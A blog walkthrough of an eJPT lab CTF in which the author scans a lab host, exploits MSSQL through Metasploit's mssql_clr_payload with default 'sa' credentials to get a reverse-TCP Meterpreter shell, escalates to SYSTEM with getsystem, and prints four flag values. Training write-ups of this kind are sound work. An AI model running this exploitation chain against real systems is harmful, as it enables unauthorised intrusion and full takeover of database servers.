---
title: "Host & Network Penetration Testing: The Metasploit Framework CTF 1"
published: 2026-12-13
description: "Host & Network Penetration Testing: The Metasploit Framework CTF 1"
tags: [CTF, Pentest, Privilege Escalation]
category: CTF
---

Hey everyone! Welcome back to the ninth walkthrough in my eJPT series...

**Objective for Flag 1:**

> *"Gain access to the MSSQLSERVER account on the target machine to retrieve the first flag."*

**Step 1: Scanning** `target.ine.local` **with Nmap**

To see what services were exposed on `target.ine.local`, I started with a service version scan.

nmap -sV target.ine.local

**Results:**

- **Port 1433 (MSSQL):**

  `Microsoft SQL Server 2012 11.00.6020; SP3` — our primary target service!
- **Ports 139 & 445 (NetBIOS / SMB):** Windows Server 2008 R2 – 2012 file sharing.
- **Port 3389 (RDP):** Microsoft Remote Desktop (`ms-wbt-server`).

**What is MSSQL & Which Port Does It Use?**

**Microsoft SQL Server (MSSQL)** is Microsoft's relational database management system, listening by default on **TCP port 1433**. Because SQL Server runs under a dedicated Windows service account (`MSSQLSERVER` or `NT Service\MSSQLSERVER`), misconfigured or unauthenticated SQL instances can be abused to execute OS-level commands directly on the Windows host.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/22010aed-858f-4b96-854c-98e9ab6d4c3d.png)

**Step 2: Searching & Configuring** `mssql_clr_payload` **in Metasploit**

Inside `msfconsole`, I searched for modules matching `mssql 2012`.

search mssql 2012

**Results:**\
The top result was `exploit/windows/mssql/mssql_clr_payload`

**How** `mssql_clr_payload` **Works**

SQL Server supports **CLR (Common Language Runtime)** integration, allowing .NET assemblies to run as stored procedures inside the database. This module connects to MSSQL (using default `sa` credentials), temporarily enables `TRUSTWORTHY` and CLR support on the database, loads a custom .NET payload assembly, executes it to spawn a Meterpreter shell, and cleans up after itself.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/bc70fb8d-1723-4ef1-9186-0660cd9ba975.png)

**Troubleshooting the** `x86` **vs.** `x64` **Payload Architecture Error**

First, I loaded the module, set `rhosts` and ran it with the default payload.

use exploit/windows/mssql/mssql_clr_payload

set rhosts target.ine.local

run

Metasploit returned a very common error:

> `Exploit aborted due to failure: bad-config: Target SQL server arch is x64, payload architecture is x86`

**Why that happened:** By default, Metasploit assigns a 32-bit (`x86`) Meterpreter payload, whereas the target SQL Server is 64-bit (`x64`). Switching the payload to the 64-bit version fixes it immediately.

set payload windows/x64/meterpreter/reverse_tcp

Running it again succeeded cleanly and opened **Meterpreter session 1**

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/d691b20e-787d-4c91-b5c6-e1bc9d3abf9a.png)

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/98d2ad9a-97f1-4d70-8cb3-d6a22682cd4d.png)

**Step 3: Dropping Into a Windows Shell & Capturing Flag 1**

From the `meterpreter >` prompt, I opened an interactive Windows Command Prompt using `shell`.

That dropped us into `C:\Windows\system32>`. From there, I moved to the root of the `C:\` drive (`cd \`) and read `flag1.txt` using `type`.

cd\
type flag1.txt

**Commands Explained:**

- `shell`: Spawns a standard `cmd.exe` shell inside your active Meterpreter session.

**What We Found:**

- **Flag 1:** `dd98723247924dd190b43cce755f1577`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/9f6ac941-3520-489e-b606-009a224ca982.png)

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/7808ab1a-68bc-48b8-b2ba-c432f0b7bb6b.png)

**Flag 2: Windows Privilege Escalation to** `SYSTEM` **(**`SeImpersonatePrivilege`**)**

**Objective for Flag 2:**

> *"Locate the second flag within the Windows configuration folder."*

**Step 1: Hitting** `Access is denied` **on** `C:\Windows\System32\config`

The Windows configuration folder (where sensitive registry hives like `SAM`, `SECURITY`, and `SYSTEM` are stored) lives at `C:\Windows\System32\config`. When I tried to open it from our initial command shell, Windows blocked us.

Checking our current identity back in Meterpreter with `getuid` showed why. We were running as the SQL service account (`NT Service\MSSQLSERVER`), not an administrator or `SYSTEM`.

getuid

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/213f9de7-a2e1-4aef-a320-96044d74c0b3.png)

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/333390d9-bb94-4cc6-b4d9-8b9a89b8d7fa.png)

**Step 2: Checking Token Privileges (**`getprivs`**) & Escalating with** `getsystem`

**What is** `SeImpersonatePrivilege`**?**

Windows service accounts like `MSSQLSERVER` and IIS (`www-data` equivalent) almost always hold `SeImpersonatePrivilege` (and`SeAssignPrimaryTokenPrivilege`) so they can impersonate connecting clients. In penetration testing, having `SeImpersonatePrivilege` enabled is a classic golden ticket to full `NT AUTHORITY\SYSTEM` privileges using named pipe impersonation techniques (such as PrintSpooler / Potato exploits).

To verify our token privileges, I ran `getprivs` in Meterpreter.

getprivs

Sure enough, `SeImpersonatePrivilege` and `SeAssignPrimaryTokenPrivilege` were both enabled! That meant Metasploit's built-in `getsystem` command could elevate us straight to `SYSTEM`.

getsystem

getuid

**Results:**

- Metasploit escalated privileges using **(**`Named Pipe Impersonation (PrintSpooler variant)`**)**.
- Running `getuid` confirmed we were now `NT AUTHORITY\SYSTEM`—the highest privilege level on a Windows machine!

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/9a80d9c9-c403-4653-afbf-2d693da527fa.png)

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/5f7377ba-450b-4420-a591-d44361c97347.png)

**Step 3: Accessing** `C:\Windows\System32\config` **& Capturing Flag 2**

Now that we held `SYSTEM` privileges, I dropped back into `shell`, navigated into `C:\Windows\System32\config`, listed its contents (`dir`), and read `flag2.txt`.

cd C:\\Windows\\System32\\config

dir

type flag2.txt

**What We Found:**

- **Flag 2:** `362eeea6cdc045679b4f62020459c9ca`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/2f4d4136-a354-4d1d-9429-20b05b48f9be.png)

Flag 3: Searching the Windows System Directory

**Objective for Flag 3:**

> *"The third flag is also hidden within the system directory. Find it to uncover a hint for accessing the final flag."*

**Step 1: Searching** `C:\Windows` **Recursively for Flag Files**

Because we already hold `NT AUTHORITY\SYSTEM` privileges, we can search across every restricted subfolder inside `C:\Windows` in one shot using the Windows `dir` command with wildcards and recursive flags.

dir C:\\Windows\*flag\* /s /b

**Flags Explained:**

- `*flag*`: **Wildcard Pattern.** Matches any file or folder name containing the word `flag` (case insensitive on Windows).
- `/s`: **Subdirectories.** Searches `C:\Windows` and every subfolder underneath it recursively.
- `/b`: **Bare Format.** Strips out file sizes, timestamps, and headers so it prints clean, full file paths you can copy and paste right away.

**Results:**\
Two paths popped up immediately:

- `C:\Windows\System32\config\flag2.txt` *(Flag 2, which we already grabbed)*
- `C:\Windows\System32\drivers\etc\EscaltePrivilageToGetThisFlag.txt`

  ![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/d2cda353-202a-4483-ba69-043a4f7b71bc.png)

Step 2: Reading `EscaltePrivilageToGetThisFlag.txt` to Capture Flag 3

Next, I printed the contents of the file using `type`.

type C:\\Windows\\System32\\drivers\\etc\\EscaltePrivilageToGetThisFlag.txt

**What We Found:**

- **Flag 3:** `7ee55bac715643b1b62869f9ac1118b3`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/d6d38d53-09ac-49de-b57c-d87761f1e131.png)

**Flag 4: Searching the Administrator Profile Directory**

**Objective for Flag 4.**

> *"Investigate the Administrator directory to find the fourth flag."*

**Step 1: Searching** `C:\Users\Administrator` **Recursively**

With our `NT AUTHORITY\SYSTEM` shell still active, I ran a recursive `dir` search across the `Administrator` user profile directory to locate the final flag.

dir C:\\Users\\Administrator\*flag\* /s /b 2>null

In Windows Command Prompt,typing `2>null` redirects errors to a file named `null` in your current directory.

**Results:**

- `C:\Users\Administrator\Desktop\flag4.txt`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/d7b4af69-cf68-442d-a096-d3c3de279c15.png)

**Step 2: Reading** `flag4.txt` **to Capture Flag 4**

Next, I printed the contents of `flag4.txt` using `type`.

type C:\\Users\\Administrator\\Desktop\\flag4.txt

**What We Found:**

- **Flag 4:** `5a2cee21608347d4aee3e0a6f470b509`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/ecb24d52-2f2d-4b5c-947d-5afd90e2d4fc.png)

Thanks for following along with this ninth eJPT walkthrough...
